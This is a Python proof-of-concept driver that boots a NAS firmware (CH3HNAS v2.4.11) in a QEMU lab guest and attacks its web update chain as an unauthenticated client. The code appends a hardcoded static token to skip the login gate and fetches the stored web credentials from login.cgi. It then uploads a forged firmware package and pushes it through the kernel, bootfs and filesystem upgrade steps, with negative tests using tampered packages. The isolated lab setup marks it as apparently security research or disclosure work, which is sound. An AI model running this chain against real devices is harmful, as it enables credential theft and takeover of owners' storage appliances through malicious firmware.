"""B10-08 PoC driver (host side).

Boots the lab guest (vendor CH3HNAS v2.4.11 userspace, substitute kernel) once and drives the vendor
web update chain over the loopback port forward exactly as an unauthenticated network client would:
no Cookie header, no login, only the static token string that the firmware's own ajax.js appends.

usage: poc_vm.py <package dir> [stage ...]   stages: gate forged full negative   (default: all)
"""
import hashlib
import http.client
import json
import os
import re
import shlex
import signal
import socket
import subprocess as sp
import sys
import time
from pathlib import Path

O = Path(os.environ['O'])
W = Path(os.environ['W'])
K = Path(os.environ['K'])
pk = Path(sys.argv[1])
stages = sys.argv[2:] or ['gate', 'forged', 'negative']
d = O / 'poc'
d.mkdir(exist_ok=True)
raws = d / 'http'
raws.mkdir(exist_ok=True)
console = d / 'console.log'
TOKEN = 'Conceptronic2009'
results = []


def stamp():
    return time.strftime('%H:%M:%S')


with socket.socket() as sock:
    sock.bind(('127.0.0.1', 0))
    port = sock.getsockname()[1]
cmd = ['qemu-system-arm', '-name', 'B10-08-poc', '-M', 'virt,highmem=off', '-cpu', 'cortex-a15', '-m', '512M',
       '-smp', '1', '-accel', 'tcg,thread=single', '-nodefaults', '-no-user-config', '-display', 'none',
       '-monitor', 'none', '-serial', 'file:' + str(console), '-no-reboot',
       '-kernel', str(K / 'vmlinuz-6.1.0-50-armmp'), '-initrd', str(W / 'poc.cpio'),
       '-append', 'console=ttyAMA0,115200 rdinit=/lab/early panic=-1 loglevel=7',
       '-netdev', f'user,id=nic0,restrict=on,ipv6=off,net=192.168.0.0/24,host=192.168.0.1,dhcpstart=192.168.0.35,'
                  f'hostfwd=tcp:127.0.0.1:{port}-192.168.0.35:80',
       '-device', 'virtio-net-device,netdev=nic0,mac=00:40:d0:13:c3:48', '-device', 'virtio-rng-device']
(d / 'qemu.argv').write_text(shlex.join(cmd) + '\n')


def stop(*_):
    raise KeyboardInterrupt()


signal.signal(signal.SIGTERM, stop)
signal.signal(signal.SIGHUP, stop)


def verdict(body):
    text = body.decode('latin1')
    # setup.cgi:46 prints this only inside the token gate (the line-4 cookie check is in every response)
    if 'document.cookie = "2L:"' in text:
        return 'login-redirect'
    for key in ('-finish-', 'error', 'no'):
        if re.search(r'(^|\n)' + re.escape(key) + r'(\n|$)', text):
            return key
    return '?'


def request(name, method, path, body=None, headers=None, note='', timeout=int(os.environ.get('B10_TIMEOUT', 420))):
    hdr = dict(headers or {})
    line = []
    t0 = time.monotonic()
    rec = dict(name=name, time=stamp(), method=method, path=path, headers=hdr, note=note)
    status, raw = None, b''
    try:
        c = http.client.HTTPConnection('127.0.0.1', port, timeout=timeout)
        c.request(method, path, body=body, headers=hdr)
        r = c.getresponse()
        resp_body = r.read()  # http.client strips the status line and headers; rebuild them for the raw dump
        status = f'HTTP/{r.version / 10:.1f} {r.status} {r.reason}'
        hdrs = r.getheaders()
        rec.update(response_headers=dict(hdrs))
        raw = (status + '\r\n' + ''.join(f'{k}: {v}\r\n' for k, v in hdrs) + '\r\n').encode('latin1') + resp_body
        c.close()
    except Exception as e:  # keep going; the transcript records the failure
        rec['exception'] = repr(e)
    dt = time.monotonic() - t0
    if rec.get('exception'):
        resp_body = b''
    (raws / (name + '.raw')).write_bytes(raw)
    rec.update(status=status, seconds=round(dt, 2), request_body_bytes=len(body) if body else 0,
               request_body_sha256=hashlib.sha256(body).hexdigest() if body else None,
               response_bytes=len(raw), response_body_bytes=len(resp_body),
               response_sha256=hashlib.sha256(raw).hexdigest(), verdict=verdict(resp_body) if raw else None)
    results.append(rec)
    with (d / 'transcript.txt').open('a') as tr:
        tr.write(f"[{rec['time']}] {name}: {method} {path}\n")
        if note:
            tr.write(f"    {note}\n")
        for k, v in hdr.items():
            tr.write(f"    request header: {k}: {v}\n")
        tr.write("    request header: no Cookie header, no Authorization header (unauthenticated client)\n")
        if rec.get('exception'):
            tr.write(f"    !! exception: {rec['exception']}\n")
        tr.write(f"    -> {status} in {rec['seconds']} s, {len(resp_body)} body bytes\n")
    print(f"{name}: {status} {rec['seconds']}s {rec['verdict']}", flush=True)
    return resp_body


def cgi_qs(func, pkg, token=True):
    t = str(int(time.time() * 1000))  # ajax.js:60 appends a millisecond timestamp, then the static token
    return f'/cgi-bin/setup.cgi?{func}&/tmp/{pkg}&{t}' + (f'&{TOKEN}' if token else '')


def show(resp_body, keep=60):
    """CGI body without the constant HTML header that setup.cgi prints in lines 2-4."""
    text = resp_body.decode('latin1')
    cut = text.split('<BODY>', 1)
    text = cut[1] if len(cut) == 2 else text
    if text.startswith("document.location="):
        text = '<SCRIPT>...' + text
    lines = [ln.rstrip() for ln in text.strip('\n').split('\n')]
    return '\n'.join('    | ' + ln for ln in lines[:keep])


def upload(pkg):
    blob = (pk / pkg).read_bytes()
    boundary = 'B10-08-boundary'
    body = (f'--{boundary}\r\nContent-Disposition: form-data; name="file"; filename="{pkg}"\r\n'
            f'Content-Type: application/octet-stream\r\n\r\n').encode() + blob + f'\r\n--{boundary}--\r\n'.encode()
    return request('upload_' + pkg[:-4], 'POST', '/cgi-bin/upload', body,
                   {'Content-Type': f'multipart/form-data; boundary={boundary}',
                    'Content-Length': str(len(body))},
                   note=f'multipart body {len(body)} bytes, file {pkg} sha256 {hashlib.sha256(blob).hexdigest()[:16]}...')


def chain(pkg, steps, prefix=''):
    out = {}
    for func in steps:
        name = f'{prefix}{func.lower()}_{pkg[:-4]}'
        out[func] = request(name, 'GET', cgi_qs(func, pkg))
    return out


def body_of(name):
    return (raws / (name + '.raw')).read_bytes().partition(b'\r\n\r\n')[2]


def record(label, resp):
    text = resp.decode('latin1').split('<BODY>', 1)[-1]
    with (d / 'transcript.txt').open('a') as tr:
        tr.write(f"    ---- {label}: response body after the constant <BODY> header ----\n")
        tr.write('\n'.join('    | ' + ln.rstrip() for ln in text.strip('\n').split('\n')[:70]) + '\n')


info = dict(started=time.strftime('%FT%T%z'), host_port=port, pid=None, stages=stages)
with (d / 'transcript.txt').open('w') as tr:
    tr.write(f"# B10-08 PoC transcript {info['started']} - guest http://192.168.0.35/ via 127.0.0.1:{port}\n")
    tr.write("# Each request is sent by a plain HTTP client: no cookie, no login, no credentials.\n")
with (d / 'qemu.stderr').open('wb') as err:
    start = time.monotonic()
    p = sp.Popen(cmd, stdin=sp.DEVNULL, stdout=err, stderr=err)
    info['pid'] = p.pid
    (d / 'vm.pid.txt').write_text(str(p.pid) + '\n')
    print('QEMU', p.pid, 'port', port, flush=True)
    try:
        ready = False
        while p.poll() is None and time.monotonic() - start < 150:
            time.sleep(1)
            data = console.read_bytes() if console.exists() else b''
            if b'Kernel panic' in data:
                info['reason'] = 'panic'
                break
            if b'[lab] snapshot-1-end' in data and not ready:
                time.sleep(3)
                r = request('00_get_index', 'GET', '/')
                ready = len(r) > 0 and results[-1]['status'] == 'HTTP/1.0 200 OK'
                if ready:
                    break
        if not ready:
            info['reason'] = 'not-ready'
            raise KeyboardInterrupt
        if 'gate' in stages:
            resp = request('01_gate_no_token', 'GET', cgi_qs('Kernel_upgrade', 'forged.tar', token=False),
                           note='same request without the static token')
            record('no token', resp)
            resp = request('02_gate_token_no_cookie', 'GET', cgi_qs('Kernel_upgrade', 'forged.tar'),
                           note='static token appended, still no cookie/session')
            record('token, no cookie (no package uploaded yet -> vendor answers "no")', resp)
            resp = request('03_login_cgi_webmaster', 'GET', f'/cgi-bin/login.cgi?webmaster&1&{TOKEN}',
                           note='what login.js fetches and compares in the browser')
            record('stored web credentials', resp)
        if 'forged' in stages:
            resp = upload('forged.tar')
            record('upload', resp)
            chain('forged.tar', ['Decompression'])
            record("Decompression", body_of("decompression_forged"))
            chain('forged.tar', ['Kernel_upgrade', 'Bootfs_upgrade', 'FileSystem_upgrade'])
            for s in ('kernel', 'bootfs', 'filesystem'):
                record(s, body_of(f'{s}_upgrade_forged'))
        if 'negative' in stages:
            for pkg in ('tampered.tar', 'othermodel.tar', 'bypass.tar'):
                resp = upload(pkg)
                record('upload', resp)
                chain(pkg, ['Decompression', 'Kernel_upgrade'])
                record('Decompression', body_of(f'decompression_{pkg[:-4]}'))
                record('Kernel_upgrade', body_of(f'kernel_upgrade_{pkg[:-4]}'))
        time.sleep(12)  # let the guest's tmpwatch record the final state of /tmp
        info['reason'] = 'done'
    except KeyboardInterrupt:
        info['reason'] = 'stopped'
    finally:
        if p.poll() is None:
            p.terminate()
            try:
                p.wait(timeout=5)
            except sp.TimeoutExpired:
                p.kill()
                p.wait()
        info.update(exit_code=p.returncode, ended=time.strftime('%FT%T%z'), elapsed_s=round(time.monotonic() - start, 1))
        (d / 'results.json').write_text(json.dumps(dict(run=info, results=results), indent=1) + '\n')
if console.exists():
    raw = console.read_bytes()
    for key in ['ps', 'ifconfig', 'netstat', 'mounts', 'net/tcp', 'net/udp', 'sockets', 'messages', 'tmpwatch']:
        for i, b in enumerate(raw.split(('---BEGIN ' + key + '---\r\n').encode())[1:], 1):
            block, sep, _ = b.partition(('\r\n---END ' + key + '---').encode())
            if sep:
                (d / (key.replace('/', '-') + f'.{i}.txt')).write_bytes(block)
for r in results:
    print(f"{r['name']:34s} {str(r['status']):22s} {r['seconds']:7.2f}s  {r['verdict']}", flush=True)
print(info, flush=True)
